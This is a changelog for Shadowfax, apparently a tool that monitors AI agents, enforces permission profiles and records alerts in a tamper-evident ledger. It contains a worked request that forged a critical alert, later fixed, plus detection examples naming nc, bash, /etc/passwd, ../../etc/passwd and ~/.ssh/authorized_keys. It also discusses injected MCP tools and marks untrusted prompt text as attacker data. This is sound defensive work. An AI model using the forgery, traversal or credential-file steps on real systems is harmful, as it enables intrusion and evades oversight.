  count — so the reviewer's attack still retires the alert — but an ingest that
  retires an alert already raised now records which, under `shadowfax-ingest`,
  and raises **`history_rewritten`** (high) naming the credential, the actor and
  the categories. A policy change retiring alerts is the analyst's own doing and
  raises nothing; neither does a late event that changes no conclusion. The
  event type is reserved.
- **Reserved actors** (6): `shadowfax-auth` and `shadowfax-ingest` are refused on
  `/events`, as a findings subject and as a manifest agent.
- **The throttle race** (7): each sign-in (and password-change) attempt is read
  and recorded as a failure under one write lock *before* the PBKDF2 check, and
  cleared on success. Concurrent guesses see each other.
- **Bounded login fields** (8): username ≤ 64, password ≤ 1,024, refused before
  anything is written.
- **Must-change everywhere** (9): `allow_ingest` and the stream's bearer path
  refuse must-change sessions.
- **Ingest keys learn counts, not contents** (10): `{"alerts": {"count": n}}`.
- **Compose binds `127.0.0.1:8000`** (11).
- **Leading slashes collapsed** before matching (12).
- **Inert prompt text** (13): untrusted strings are JSON-encoded with `<` and `>`
  as `\u003c`/`\u003e`, and the evidence block says that everything in it is
  attacker-influenced data.
- **ASCII-only emitter names** (14): `[A-Za-z0-9][A-Za-z0-9._-]{0,63}`.
- **CLI credentials stay home** (15): a saved token or key is sent only to the
  URL it was saved with; redirects are refused; `login -p` warns that the
  password is now in shell history.

### Tests

**629** API checks (from 593). Every fix was broken on purpose and the right
check failed — including the two concurrency fixes: reading the ledger head
outside the lock failed the ledger check, and returning sign-in to
check-then-write failed the race check. One new check crashed rather than
failed when its fix was removed; it was rewritten to fail cleanly.

## Version 0.20.0

Two things that matter once Shadowfax is running somewhere other people's
software can reach it: how much one credential may send, and whether the image
you pulled is the one this repository built.

### Added: an ingest budget per credential

v0.17.1 bounded each request. Nothing bounded how many requests a client sends:
a runaway agent harness, or a stolen API key, could post valid events as fast as
it liked, and every one is written, chained into the ledger and rescanned. That
was the one item from the outside review of v0.17.0 left open.

- **A budget per credential** — each API key and each signed-in user — of
  events per minute (`SHADOWFAX_INGEST_EVENTS_PER_MINUTE`, default 6,000), as a
  token bucket: up to a minute's worth at once, refilling continuously.
  `POST /events` spends one per event, `POST /findings` one per finding, a
  manifest one. **An empty request still spends one**, so a flood of tiny
  requests is counted too.
- **Over budget, the request is refused whole** with `429` and an exact
  `Retry-After`, and nothing in it is stored. Half a batch would be worse than
  none: the client could not tell which half. Accepted requests carry
  `X-RateLimit-Limit` and `X-RateLimit-Remaining`, so a well-behaved harness
  can pace itself rather than discover the limit.
- **A flood is a finding.** The first refusal of an episode is written into
  Shadowfax's own ledger under a new platform actor, `shadowfax-ingest`, and
  raises **`ingest_flood`** (high), naming the credential. A key pushing past
  its budget is either misconfigured or no longer in the hands it was issued
  to, and an analyst should hear about it the way they hear about a
  brute-force attempt on the front door. Further refusals in the same episode
  are not recorded again — otherwise a flood would become a flood of evidence.
- `ingest_throttled` is a **reserved event type**: `POST /events` refuses it,
  and the detector honours it only under the platform's own actor, so nobody
  can frame a credential (or a person) with a fake flood.
- A budget smaller than the largest allowed batch is **refused at startup** —
  a full batch could never fit, however long the client waited, which would be
  a ban disguised as a limit. So are `0`, negatives and non-numbers.
- `shadowfax-ingest` joins `shadowfax-auth` in `dormancy_exempt_actors`.

### Added: signed images

Since v0.17 the published image has carried build provenance and an SBOM. It
has not carried any way to check it came from here: anyone with push access to
the package could have put an image there.

- **Keyless signing with Sigstore cosign.** The publish job asks GitHub for a
  short-lived identity token (`id-token: write`, granted to that job alone),
  trades it for a certificate naming this repository, this workflow and this
  release tag, signs the image **by digest**, and records the signature in
  Sigstore's public transparency log. No private key exists anywhere to leak.
- **Verified as a stranger would, before anything else is checked.** The job
  runs `cosign verify` pinned to the exact identity that should have signed:
  this repository's `ci.yml`, at this release's tag, through GitHub's issuer. A
  signature from another workflow, a fork or a branch fails the release.
- The job summary and the README carry the command anyone can run:

  ```bash
  cosign verify ghcr.io/jh-infosec/shadowfax:0.20.0 \
    --certificate-identity-regexp '^https://github.com/jh-infosec/Shadowfax/.github/workflows/ci.yml@refs/tags/v' \
    --certificate-oidc-issuer https://token.actions.githubusercontent.com
  ```

Like the publish job itself, signing can only run on GitHub, on a release. Its
first real run is the v0.20.0 release. The workflow passes `actionlint` and
`shellcheck`, and the suite checks its shape: the token is granted to the
publish job alone, the digest is signed after the push, and the verification is
pinned to the exact identity and runs before the image is pulled back.

### Tests

**593** API checks (from 567). Every new guard was broken on purpose and the
right check failed: every refusal treated as a new episode; `POST /events` not
charged; empty requests free; `ingest_flood` honoured under any actor;
`Retry-After` not computed; the identity token removed; the verification
loosened to accept any signer.

## Version 0.19.0

Until now nobody could change a password. Not an analyst whose password had
leaked, not an admin who wanted to lock someone out of an account — and not the
admin of a published image, holding the random password that image had printed
into its log. Every credential Shadowfax ever issued was permanent.

### Added

- **Change your own password** — `POST /auth/password`, a **Change password**
  button in the dashboard, and `shadowfax passwd`.
  - The **current password is required**, even though the caller is signed in.
    A session left open on someone else's screen must not be enough to take the
    account over.
  - Wrong guesses go through **the same throttle as sign-in**, against the same
    (username, source) scope, and are recorded as `auth_failure` events like
    any failed sign-in. A stolen session cannot be turned into an unthrottled
    oracle for the account's real password.
  - **Every other session is signed out**; the one making the change stays
    signed in. Their live streams close at the next keepalive (v0.17.1).
- **An admin resets someone else's password** — `POST /users/{name}/password`
  and `shadowfax passwd --user NAME [--generate]`.
  - `generate: true` has Shadowfax choose a 24-character password and return it
    exactly once, so an admin never invents one or reuses one. An
    admin-chosen password is not echoed back.
  - **Every session the user had is ended at once** — the usual reason for a
    reset is that the old password, or a session, is no longer trusted.
  - The new password is one the admin has seen, so it is **marked
    must-change**. Until the owner replaces it, their session can see who it
    is, change the password and sign out — and nothing else. That is enforced
    by the server, so a client that skips the prompt gains nothing. The
    dashboard shows only the change screen until it is done.
  - An admin cannot reset **their own** password this way, because it would
    skip the current-password check.
- **A password policy** (`auth.password_problems`), applied to new users,
  changes and resets: at least 12 characters, at most 1,024 (so one request
  cannot ask for a key derivation over megabytes), not the username, not one of
  the passwords always tried first. Length rather than composition rules —
  "must contain a digit and a symbol" mostly produces `Password1!`. Refusals
  list every problem, in the API, the CLI and the dashboard.
- **In the ledger:** `password_changed` (with how many other sessions were
  ended) and `password_reset` (naming the admin who did it), written into the
  same hash-chained log as everything else under `shadowfax-auth`.
- `must_change_password` and `password_changed_at` on users, added to existing
  databases on startup.

### Not changed, on purpose

- **The first admin's generated password (v0.17) is not forced to change.**
  It is random and shown once in a log — but forcing a change would break
  `docker exec shadowfax python demo.py --password <it>`, which is the first
  thing most people run. The startup banner now says how to change it.
- **The bootstrap password from the environment is exempt from the policy**,
  so `SHADOWFAX_ADMIN_PASSWORD=admin` for local use keeps working, with the
  warning it has always printed.
- **No self-service "forgot password".** That needs a channel Shadowfax does
  not have (mail), and a reset link is a credential of its own. An admin
  resets; the user changes.

### Tests

**567** API checks (from 530) and **26** dashboard checks (from 23). The new
browser checks create a throwaway user, reset it over the API, sign in as it
in a fresh browser, and confirm the dashboard shows only the forced change
screen, refuses a short password on screen, and loads with data once the
password is replaced.

Each guard was broken on purpose and the right check failed: the must-change
rule not enforced; the caller signed out by their own change; other sessions
surviving; the current password not checked; the change endpoint not
throttled; a reset not marked must-change; a reset not ending sessions; an
admin resetting themselves. Rendering the dashboard despite a required change
failed the browser check. The suite's own accounts now use a compliant
password — they were `pw`.

## Version 0.18.0

v0.16 gave each agent a permission profile: what it is **allowed** to do. The
framework running the agent already knows something else about it: what it is
**able** to do — its tool list, the MCP servers it is connected to. Nobody
compared the two. An agent started with `bash` whose profile never granted
`bash` is a permission violation waiting for its first call, and until now the
only way to find out was to wait for that call.

This version also fixes a hole in the findings ingest that building it exposed.

### Fixed first: a raw event could forge a native alert

`POST /findings` validates an envelope carefully: an emitter may not use one of
Shadowfax's own categories, and the whole document is rejected on any error.
But `POST /events` also accepted events of type `finding`, and the detector
turned them into alerts **without any of those checks**. One request from
anyone with ingest access did this:

```
POST /events  [{"actor_id": "user-alice", "event_type": "finding",
                "metadata": {"finding": {"key": "canary_triggered", "severity": "critical",
                             "title": "touched the honeytoken", ...},
                             "source": {"tool": "shadowfax"}}}]

→ critical  canary_triggered  "touched the honeytoken — reported by shadowfax"
```

That is a forged critical alert, in a category that should only ever mean
Shadowfax's own honeytoken detector fired, attributed to Shadowfax, against a
named person. It came in with v0.11 and nothing caught it until now — found
while adding a second event type that, like findings, must arrive only through
a validating endpoint.

Three layers now:

- **`POST /events` refuses reserved event types** (`finding`,
  `capability_manifest`) with a 400 naming the endpoint to use instead. One
  reserved event refuses the whole batch, and nothing in it is stored.
- **The detector refuses a stored finding** whose key is a native category or
  whose emitter is `shadowfax`. Rows forged before v0.18 may already be in a
  database; this means the next rescan retires them rather than keeping them.
- **An envelope may not name `shadowfax` as its `source.tool`**, in any
  capitalisation. Shadowfax's own export still uses the name; its ingest
  refuses it.

### Added: capability manifests

`POST /agents/{agent_id}/manifest` takes the agent's tool list, posted by
whatever starts the agent (an ingest API key is enough — a harness reports its
own agent). Shadowfax reports three things from it:

| Category | Severity | When |
|---|---|---|
| `excess_capability` | high if the profile denies a tool, else medium | the agent is configured with tools its profile does not grant — reported when the manifest arrives, before any of them is used |
| `capability_drift` | low | a later manifest adds tools the previous one did not have |
| `unlisted_tool_call` | medium | the agent calls a tool that is not in its latest manifest |

The third is the one that only a comparison can find. An agent calling a tool
its own configuration does not list either has a wrong manifest, or got that
tool from somewhere its configuration does not account for — an injected MCP
server, a tool smuggled in at runtime. Neither is visible from the calls alone
or from the configuration alone.

**Accepted shapes**, because there is no single standard: bare tool names,
Anthropic and MCP tool objects (`{"name": ...}`), OpenAI function tools
(`{"type": "function", "function": {"name": ...}}`), and MCP `tools/list`
results per server. MCP tools are namespaced `mcp__<server>__<tool>`, the
convention Claude Code uses, so a profile pattern `mcp__github__*` lines up —
and an agent calling plain `create_issue` still counts as calling the listed
`mcp__github__create_issue`.

**Only names are kept.** Descriptions and schemas are dropped on arrival: the
comparison needs nothing else, and a tool description is exactly where a long
injected instruction would sit.

**Strict, like the envelope.** A tool in a shape Shadowfax does not recognise
rejects the whole manifest, naming the path. Keeping the tools it could read
and dropping the rest would turn "we could not parse this" into "the agent does
not have this", which is the one mistake a capability inventory cannot make.

**Once each.** A tool reported as excess is not reported again by every later
manifest that still has it; an unlisted tool is reported on its first call, not
on every call. An identical manifest posted again is acknowledged and not
stored — agents restart, and a harness may send the same list every time.

**Stored as an event**, like a finding, so alerts stay a pure function of
(events, policy): grant the tool in the profile and the excess alert goes; a
manifest is never judged as though the agent had touched something, and it
does not count towards rate or dormancy.

Also:

- **`shadowfax manifest <agent> <file|->`** — accepts a bare tools array too,
  and exits 1 if any tool exceeds the profile, so a harness can refuse to start
  an over-provisioned agent: `shadowfax manifest build-agent-2 tools.json || exit 1`.
- **Declared capabilities in the actor drawer**, under declared permissions:
  every configured tool marked granted, not granted, or denied, with what
  changed since the previous manifest.
- **The sample recon agent** now has a manifest: started with `bash` (which its
  profile denies — `excess_capability`, high) and without `nc` (which it calls —
  `unlisted_tool_call`). The demo's Act 1 registers the churn agent's tools,
  `bash` among them, one step before it uses `bash`.
- Twenty-one native categories, from eighteen.

### Tests

**530** API checks (from 484) and **23** dashboard checks (from 21).

Each new guard was broken on purpose and the right check failed: raw reserved
events accepted; the detector honouring a native key; the detector honouring a
`shadowfax` emitter; an envelope claiming to be Shadowfax; excess re-reported;
unlisted calls reported per call; bare MCP names not matched; a manifest judged
as an action. Two checks were vacuous on the first attempt and were fixed
before shipping: the forged rows each tripped *both* detector guards, so
removing either guard alone failed nothing (each row now trips exactly one);
and "a manifest is not judged as an access to a target" used an agent with no
target allow-list, so it could not fail (it now uses one that has one, and
asserts that first).

## Version 0.17.1

Two findings from an outside review of v0.17.0, both confirmed and both fixed.
Each mattered most once Shadowfax is reachable by other people or systems —
which publishing an image in v0.17.0 made much more likely.

### Fixed: the session token rode in the live stream's URL

The dashboard's live updates use Server-Sent Events, and the browser's
`EventSource` cannot set an `Authorization` header. So the dashboard opened
`GET /stream?token=<session token>` — and a URL is exactly what every web
server, reverse proxy and load balancer writes to its access log. Shadowfax's
own server log showed it:

```
"GET /stream?token=aYW3_Fvz…(the whole session token)… HTTP/1.1" 200 OK
```

That token is a twelve-hour session. Anyone who could read the logs could act
as that analyst.

Now the dashboard asks for a **stream ticket** first — `POST /stream/ticket`,
with the session token in a header where it belongs — and opens the stream with
`?ticket=` instead. A ticket (`tickets.py`):

- is **single-use**: redeeming it removes it, so a ticket copied out of a log
  has already been spent by the connection that put it there;
- **expires after 30 seconds** if unused;
- is **bound to the session that asked for it**;
- is held only as a SHA-256 fingerprint, like sessions and API keys;
- is capped at five outstanding per session (oldest evicted), so minting them
  in a loop costs bounded memory.

**`?token=` is refused**, with a 401 that says what to do instead, rather than
kept working for compatibility: every request that still used it would be one
more session token in a log. Non-browser clients may still send
`Authorization: Bearer`. A client still sending `?token=` will, of course, have
that URL logged by whatever it passes through — the refusal stops Shadowfax
honouring it, and the dashboard no longer sends it.

**Signing out now ends the stream.** Previously a stream, once open, lived on
after its session was revoked. It now re-checks the session at every keepalive
and closes with a `goodbye` event when the session is gone.

The dashboard reconnects by itself rather than leaving it to `EventSource`,
whose built-in retry would reuse the same — already spent — ticket. Each attempt
asks for a fresh one, backing off to 30 seconds, and re-queries on reconnect
because changes made while it was disconnected were never signalled.

### Fixed: nothing bounded what one client could make Shadowfax parse

Every ingest request is parsed, written to SQLite, chained into the ledger and
followed by a rescan of each actor it touched. Nothing limited any of it: one
authenticated client — a misconfigured harness, a compromised API key — could
post a million events, or one event with a hundred megabytes of metadata.
Three layers now (`limits.py`), each catching what the one before cannot:

| Layer | Default | Setting | Refusal |
|---|---|---|---|
| Whole request body | 2 MiB | `SHADOWFAX_MAX_BODY_BYTES` | 413 |
| Events per request, findings per envelope | 1,000 | `SHADOWFAX_MAX_EVENTS_PER_REQUEST` | 413 |
| Metadata per event | 16 KiB | `SHADOWFAX_MAX_METADATA_BYTES` | 422 |
| Identifiers (`actor_id` 256, `target` 2,048, …) | fixed | — | 422 |

The body limit is the one that protects memory, because the others can only run
after the JSON has been parsed — and parsing a gigabyte is the attack. It is
enforced by ASGI middleware *before* anything reads the body: a declared
`Content-Length` over the limit is refused without reading a byte, and a
chunked body with no declared length is counted as it arrives and cut off the
moment it goes over. The middleware sits inside CORS, so a browser can read the
413 rather than seeing a mysterious network error.

Every refusal names the limit and the setting, so a well-behaved client can
split its batch and resend. A nonsensical setting (`0`, `-5`, `lots`) stops
Shadowfax at startup rather than being quietly ignored. Empty actor ids, which
were accepted before, are refused.

**What this does not do is rate-limit.** A client can still send many small,
valid requests, and the event store grows with each — by design, since an
append-only evidence log that dropped events under load would be a worse
problem. Bounding volume over time belongs at whatever proxy exposes Shadowfax
to other systems.

### Tests

**484** API checks (from 446) and **21** dashboard checks (from 19). New:
tickets as a pure object (single use, expiry, fingerprint-only storage, the
per-session cap and that it leaves other sessions alone); the endpoints (who may
ask, `?token=` refused with directions, a fresh ticket admitting and a spent one
not); signing out ending an open stream; every limit at its boundary (1,000
events in, 1,001 out; 256-character id in, 257 out); the body limit with and
without a declared length; CORS headers on the 413; and nonsensical settings
refused. The new browser check opens the dashboard and confirms the live stream
connects while no URL the page requests contains the session token.

Verified against a running server as well: the access log now records only
spent tickets, a reused ticket gets a 401, and signing out closed an open
stream with `goodbye` at its next keepalive.

## Version 0.17.0

Shadowfax could be built and run, but only by someone willing to clone the
repository and build it. The first thing a reviewer tries is to run the thing,
and every step before that is a reason not to. This publishes the image: from
v0.17.0, every GitHub release becomes

```bash
docker run -d -p 8000:8000 -v shadowfax-data:/data ghcr.io/jh-infosec/shadowfax
```

Publishing something anyone can run changes what it is allowed to ship with, so
most of this version is about that rather than about the push.

### Added

- **A `publish` job in CI.** Runs only when a release is published on
  github.com, and only after the test suite and the end-to-end replay have
  passed on that exact commit (`needs: [checks, container]`). A push to `main`
  never publishes. Tags `v0.17.0` as `:0.17.0`, `:0.17` and `:latest`; a
  release ticked "Set as a pre-release" gets its own tag and never `:latest`.
  The tag rules are spelled out in the workflow rather than left to defaults.
- **The release must agree with the code.** Before anything is pushed, the job
  checks that the release tag, `VERSION` in `app.py`, `frontend/package.json`
  and the top of this changelog all say the same number. Otherwise
  `docker pull :0.17.0` would hand someone a different version wearing that
  number. The suite runs the same comparison (minus the tag) on every push, so
  the disagreement surfaces long before release day.
- **What was published is pulled back and checked.** By digest, so it is
  exactly the artifact just pushed: it starts, reports the release's version on
  `/healthz`, runs as a non-root user, and generated its admin password. The
  image that matters is the one in the registry, not the one a runner happened
  to build.
- **Provenance and an SBOM** are attached to the image (`provenance: mode=max`,
  `sbom: true`), so "how was this built, and what is in it?" has an answer that
  does not depend on trusting whoever is asking.
- **OCI labels.** `org.opencontainers.image.source` links the package to the
  repository on GitHub, and lets anyone holding the image find the code that
  built it. CI adds the version and commit.
- **A stranger's pull, tested.** After publishing, the job logs out and tries
  to pull anonymously. The first publish of a package is private until the
  owner makes it public, so this is a warning with the exact clicks, not a
  failure — but a README that tells people to pull an image they cannot see is
  a broken README, and this says so the first time.
- **`--username` / `--password` on `demo.py` and `test_dashboard.py`**, also
  read from `SHADOWFAX_ADMIN_USERNAME` / `SHADOWFAX_ADMIN_PASSWORD`.

### The published image does not ship a known password

Run from source, Shadowfax still creates `admin/admin` when no password is set,
with a loud warning — that is the right trade for development and tests. The
image is different: anyone can run it, and many will run it exactly as the
README says. A security tool that comes up with a password everybody knows is
the finding it exists to raise.

So the Dockerfile sets `SHADOWFAX_GENERATE_ADMIN_PASSWORD=1`, and an image
started without `SHADOWFAX_ADMIN_PASSWORD` generates a random password on its
first start, prints it to the log once, and stores only its PBKDF2 hash:

```
  SHADOWFAX: created the first admin account with a generated password
    username: admin
    password: 3vX…
```

Every CI run now proves it on a fresh container: `admin/admin` is refused with
a 401, and the password from the log signs in. `docker compose up`, which is
for local use, still sets its credentials explicitly and is unaffected.

### Fixed

- **An empty `SHADOWFAX_ADMIN_PASSWORD` created an admin whose password was the
  empty string.** `SHADOWFAX_ADMIN_PASSWORD=` with nothing after it is a
  mistake, and honouring it literally was the worst possible reading. It now
  counts as unset.
- **The known-password warning followed where the password came from, not what
  it was.** `docker-compose.yml` sets `admin/admin` explicitly, so it counted as
  "from the environment" and printed nothing — while the comment beside it
  promised a warning. The warning now fires whenever the password *is* `admin`.
- **`demo.py` told people to "pass --password"**, and had no such flag. Since
  v0.12. It has one now, which the generated password makes necessary.

### Tests

**446** API checks (from 424). New: the four bootstrap modes (from source,
generated, from the environment, empty), that two fresh images never share a
password, that the environment's password is never printed, that the three
version strings agree, and the shape of the workflow itself — a release
triggers it, a push cannot publish, publishing needs both test jobs, only the
publish job can write packages, the version check runs before the push, and
the pulled-back image is checked by digest. The workflow checks read
`ci.yml` with a YAML parser (`pyyaml`, added to `requirements-dev.txt`); in a
copy without `.github/` they print `SKIP` rather than passing silently.

The workflow was linted with `actionlint` and `shellcheck` (clean). The publish
job cannot run anywhere but GitHub, so its shell was exercised locally against a
running Shadowfax with `docker` swapped out, and its first real run is the
v0.17.0 release itself.

## Version 0.16.0

Every detector before this one is an inference. Lateral movement is "more
distinct targets than usual", a rate anomaly is "faster than its own baseline",
exfiltration is "more bytes than a threshold". They notice that something is
*unusual* and cannot say that it is *wrong*, because nothing ever told them what
an agent was for.

A **permission profile** is that missing statement. It declares, per agent,
which tools it was given and which targets it may touch, and Shadowfax reports
the moment a recorded action falls outside it. This is least privilege for
autonomous agents, written as policy — and it is the one detector here that
needs no baseline: an agent's very first action can breach its profile.

### Added

- **`policy.agent_permissions`** — profiles keyed by actor id or by pattern
  (`recon-agent-*`), each with any of `allowed_tools`, `denied_tools`,
  `allowed_targets`, `denied_targets` and a `description`.
- **Two new native categories**, bringing the engine to eighteen:
  - `permission_violation` — **critical** for anything explicitly denied,
    **high** for anything merely not granted. One alert per event, naming the
    profile and every way the event breached it.
  - `undeclared_agent` (**medium**) — with `"unprofiled_agents": "alert"`, an
    AI agent that nobody declared is reported once, on its first action. Only
    `ai_agent` actors: a person or service account *may* be given a profile and
    is then held to it, but is never reported for lacking one.
- **`GET /actors/{id}/permissions`** — the profile that governs an actor, and,
  given `?tool=` and/or `?target=`, whether that action would be reported. It
  does not 404 for an actor with no events: the most useful time to ask what a
  new agent may do is before it has done anything.
- **`shadowfax permissions <actor> [--tool] [--target]`** — the same question
  with an exit code (1 if the action would be reported), so a harness can ask
  before it acts.
- **Declared permissions in the actor drawer**, beside the timeline: allowed
  grants in blue, denials in red, "not restricted" and "none granted" kept
  visibly different. An alert reading *outside declared permissions* is half an
  answer until you can see what was declared.
- `permissions.py` — resolution, evaluation and validation as pure functions.
- `demo.py` Act 1 gains a step: the churn-analysis agent opens a shell and reads
  `/etc/passwd`. No statistical detector notices; its profile does, critically.

### Every design decision is a way this could otherwise fail open

- **A missing grant means unrestricted; an empty one means nothing.**
  `allowed_tools` left out says the profile does not constrain tools;
  `"allowed_tools": []` says the agent was granted none.
- **Deny wins.** Something on both lists is denied.
- **A deny matches any spelling; an allow must match the resolved one.** An
  agent reporting `/usr/bin/nc`, `NC` or `C:\tools\nc.exe` is still running
  `nc`, so a denial of `nc` catches all three. But a `python` dropped in `/tmp`
  is not the granted `python`, so allows match only as written. Targets are
  resolved before an allow-list is consulted — `/repo/../etc/shadow` is *at*
  `/etc/shadow`, so `/repo/*` does not grant it — and the alert shows both what
  was reported and where it really pointed. A traversal can neither dodge a
  deny nor ride an allow.
- **Unprovable is not granted.** A tool call that does not name its tool, or an
  event with an empty target, cannot be shown to be within an allow-list, so it
  is reported against one. Silence is not permission.
- **Deny lists are a backstop; the allow-list is the control.** A relative path
  like `../../etc/passwd` cannot be resolved without the agent's working
  directory, so no deny written as `/etc/*` will catch it. An allow-list catches
  it without trying, because it was never granted. The sample profiles lead with
  what is allowed for that reason.
- **Malformed policy is refused, not tolerated.** `"allowed_tools": "nmap"` is a
  string where a list belongs, and iterating it would quietly grant the tools
  `n`, `m`, `a` and `p`. A misspelt `alowed_tools` would leave the agent
  unrestricted with nobody told. `PUT /policy` now returns **400** with every
  problem listed (and the right spelling suggested), *before* anything is stored
  or rescanned. The dashboard's policy editor and `shadowfax policy set` show
  the problems one per line.
- **A section with no switch is on.** Writing profiles and forgetting
  `"enabled": true` should not leave them silently inert.
- **One alert per distinct breach.** An agent retrying a denied tool forty
  times has committed one breach forty times; forty identical alerts would bury
  the next, different one. Repeats stay on the timeline. A new breach — another
  tool, another target — is a new alert.
- **Ambiguity resolves the same way every time.** An exact actor id beats any
  pattern; otherwise the pattern with the most literal characters wins
  (`build-prod-*` over `build-*` over `*`), ties broken by the pattern text. A
  rescan must never move an alert because two patterns both matched.

### Asking ahead, and why Shadowfax still does not enforce

`GET /actors/{id}/permissions?tool=nc` is the detector's own judgement asked in
advance, and a test holds the two to the same answer across allowed and denied
cases: a runtime told "yes" must not then be reported. That makes it usable as a
pre-flight check from an agent harness:

```bash
shadowfax permissions build-agent-2 --tool bash || refuse_the_call
```

Shadowfax is still the observer, not the gate. A monitor that also stands
between the agent and its tools becomes the thing an attacker most wants to
stop, and one that fails closed takes every agent down with it. Enforcement
belongs in the agent's runtime; this lets that runtime ask the same question
Shadowfax will answer afterwards.

### Policy, so history is re-judged

A profile is policy, and alerts are a pure function of (events, policy). Declare
a profile for an agent that has been running for a month and every one of its
recorded actions is judged against it on the rescan — including the ones from
before the profile existed. Declaring one for a flagged agent clears its
`undeclared_agent` alert. Switching profiles off removes every alert they
raised; switching them back restores the same alerts, with the same ids.

### No ATT&CK mapping, on purpose

`permission_violation` and `undeclared_agent` map to no technique. They say an
agent broke what it was *declared* to do, which is a policy fact, not an
adversary technique. When the same action is both — `bash` writing to
`~/.ssh/authorized_keys` — the detector that recognises the technique raises it
separately, and both appear on the timeline.

### Fixed

- **A dashboard test that pressed Escape to close a drawer.** The dashboard does
  not handle Escape, so the incidents drawer stayed open over the alert table
  and the filter checks only passed because typing needs no click. The first
  check that had to click a row found the overlay in the way. It now closes the
  drawer with its own button.
- **A dashboard test asserting on the wrong thing.** "A completed chain shows it
  escalated" looked for the caption *escalated high → critical*, which only
  appears when escalation changed the severity. With the replayed agent's first
  breach now critical, its incident is critical before the chain completes, and
  the check failed on a chain that *was* escalated. It now asserts the chain's
  escalated state, which is what its name claims.

### Tests

**424** API checks (from 354) and **19** dashboard checks (from 16).

Each new class of check was shown able to fail, by breaking the code it guards
and watching the right check go red: denials matched only by exact spelling;
allow-lists checked against the unresolved target; duplicate breaches no longer
collapsed; string grants tolerated; profiles needing an explicit switch;
`undeclared_agent` firing per event instead of per agent. In the browser,
rendering denials as allows failed exactly one check — *denied grants are shown
as denied* — and left the other eighteen green. The agreement test between
asking ahead and detecting afterwards carries its own guard that its cases
include both outcomes, so "they agree" cannot pass because everything was
allowed.

## Version 0.15.0

v0.11 made Shadowfax a **consumer** of the shared findings envelope. This makes
it a **producer**, so maltriage and claude-recon-agent can read Shadowfax the
way Shadowfax already reads them.

Writing both halves against the same document is the only thing that really
tests a wire format. A spec with one implementation is a spec with one opinion;
the disagreements only surface when something else has to read what you wrote.

### Added

- **`GET /findings`** (read-only, viewer). One envelope per actor, because the
  format describes a single subject. `?actor_id=` returns one; without it the
  response is a JSON array of them — and that array is **Shadowfax's own
  convenience, not part of the format**. Each element is a conformant envelope.
- **`shadowfax export`**, the mirror of `ingest`. JSON to stdout and nothing
  else, so it pipes:
  ```bash
  shadowfax export --actor apt-agent-9 | some-other-tool --envelope -
  ```
  Always JSON, with no human rendering: the output is a wire format, and a
  prettified version of it would be a different thing wearing the same name.
- **`envelope.from_alerts()`** and `finding_from_alert()` — pure translation,
  no I/O.

### The id needed no new scheme

`detectors.alert_identity` has followed the envelope's rule since **v0.3** —
`sha256(tool | subject | key | discriminator)`, where the subject is the actor,
the key is the category and the discriminator is the triggering event. A
Shadowfax alert id *is* a conformant finding id. Re-exporting unchanged data
therefore produces the same ids, and a consumer can tell "again" from "new"
exactly as Shadowfax can when ingesting.

### Shadowfax does not launder other tools' claims

**Ingested alerts are excluded from the export.** An alert carrying a
`source_tool` came from somebody else, and re-emitting it under
`source.tool: shadowfax` would restate another tool's claim in our name, with
our `validated` flag on it. Ask Shadowfax what Shadowfax found and you get
exactly that. What maltriage found is maltriage's to publish.

### Evidence is observed, and an allowlist decides what is safe to quote

`evidence` carries the triggering event as recorded — when, who, what, against
what — never the conclusion, which is the `title`. That rule is what keeps a
model out of the finding path, and it binds a deterministic emitter just as
tightly.

Metadata is quoted from an **allowlist**, not filtered by a denylist. An
envelope gets piped, stored and shared, and the spec forbids carrying secret
material, so the question is not "what should we strip" but "what do we know is
safe". Counts, thresholds, levels and flags are. An agent's `tool` and
`arguments` strings are not — a tool call is exactly where a credential ends
up, and a detection is not worth turning into a leak.

### `validated: true`, and what it is true *about*

Every Shadowfax alert is a conclusion its own deterministic engine computed over
the record it holds: a count of distinct targets, a run of failures in a window,
an ordering of tactics. None of it is a self-description passed along, so `true`
is right.

What is verified is a property of the **recorded history**, not a fact about the
world — the events were reported by the thing being watched, and Shadowfax
cannot confirm an agent really touched eight databases. That is the same scope
the hash-chained ledger claims, and it is stated rather than implied: a flag
that promises more than it can keep is worse than no flag.

### The loop is closed by construction

Shadowfax's own ingest **refuses** Shadowfax's own envelope. A finding's key
becomes an alert category, and `POST /findings` rejects any key colliding with a
native detector category — which is every key in the export.

That is not an oversight to be fixed. It means Shadowfax cannot be fed its own
output, and the feedback loop is prevented by the shape of the thing rather than
by a rule somebody has to remember.

### Tests

28 new checks. The round trip above all — what the producer emits is handed to
the consumer's own validator, for every actor. Plus the id rule holding against
`alert_identity`, re-export being stable, key and title staying separate
fields, ATT&CK as `Txxxx - Name` with URLs in `refs`, evidence quoting the event
rather than the conclusion, ingested findings not being re-emitted, the export
being refused by ingest, and the CLI piping cleanly.

One of them exists because it caught itself being useless: the secret-safety
checks originally ran against an agent tool call that tripped no detector, so
there was no finding, no evidence, and "the secret is absent" passed on an empty
envelope. The probe now trips a real detector, and a check asserts it did.

## Version 0.14.0

CI has built the dashboard since v0.13 and could not tell a built bundle from a
working one. Vite exits 0 on a page that renders nothing — a component throwing
on mount, an API field quietly renamed, a filter that drops every row all ship
green. The one part of Shadowfax a person actually looks at was the one part
nothing checked.

### Added

- **`test_dashboard.py`** — sixteen checks against a real browser, driving a
  real Shadowfax. They are the assertions a human makes when they glance at the
  dashboard and believe it: that the alerts the engine found are rendered as
  rows, that rows carry a severity and an ATT&CK technique, that the top bar's
  counts are not all zero, that an ingested finding names the tool that reported
  it, that the ledger badge reads verified, that a correlated kill chain is
  *drawn* with its tactics and its escalation, and that filtering actually
  filters.
- **A page crash is reported, not thrown.** A component that throws on mount
  takes the page with it, and the first symptom is a selector that never
  appears. That is caught and reported as a named finding with the underlying
  error, because CI fails either way but only one of them tells you what broke.
- **Console and page errors fail the run**, de-duplicated to the message —
  React reports the same mount failure several times over, and three copies of
  one error reads as three problems.
- **`playwright` in `requirements-dev.txt`**, developer-only. The shipped
  container has neither Playwright nor a browser in it and should not.
- **A CI step** between the replay and the CLI gate, so the browser checks run
  against the instance the replay has just populated.

### Checks that cannot fail are worse than no checks

Three of these started out vacuous. "A search that matches nothing empties the
table" and "clearing the search brings the rows back" both passed on a
dashboard that was already rendering nothing — zero rows before, zero after.
They are now guarded on there being rows to filter in the first place, and the
absence of rows is itself a failure.

The third was "the incidents drawer opens", which accepted any drawer longer
than fifty characters — including an empty one with a heading. It now asserts
the drawer *lists incidents*, which is what opening it is supposed to achieve.

All sixteen were verified to fail as well as pass: a component made to throw on
mount produces two failures naming the underlying error rather than a bare
timeout, and silently renaming the provenance badge's class fails exactly one
check — the one about provenance — while the other fifteen stay green.

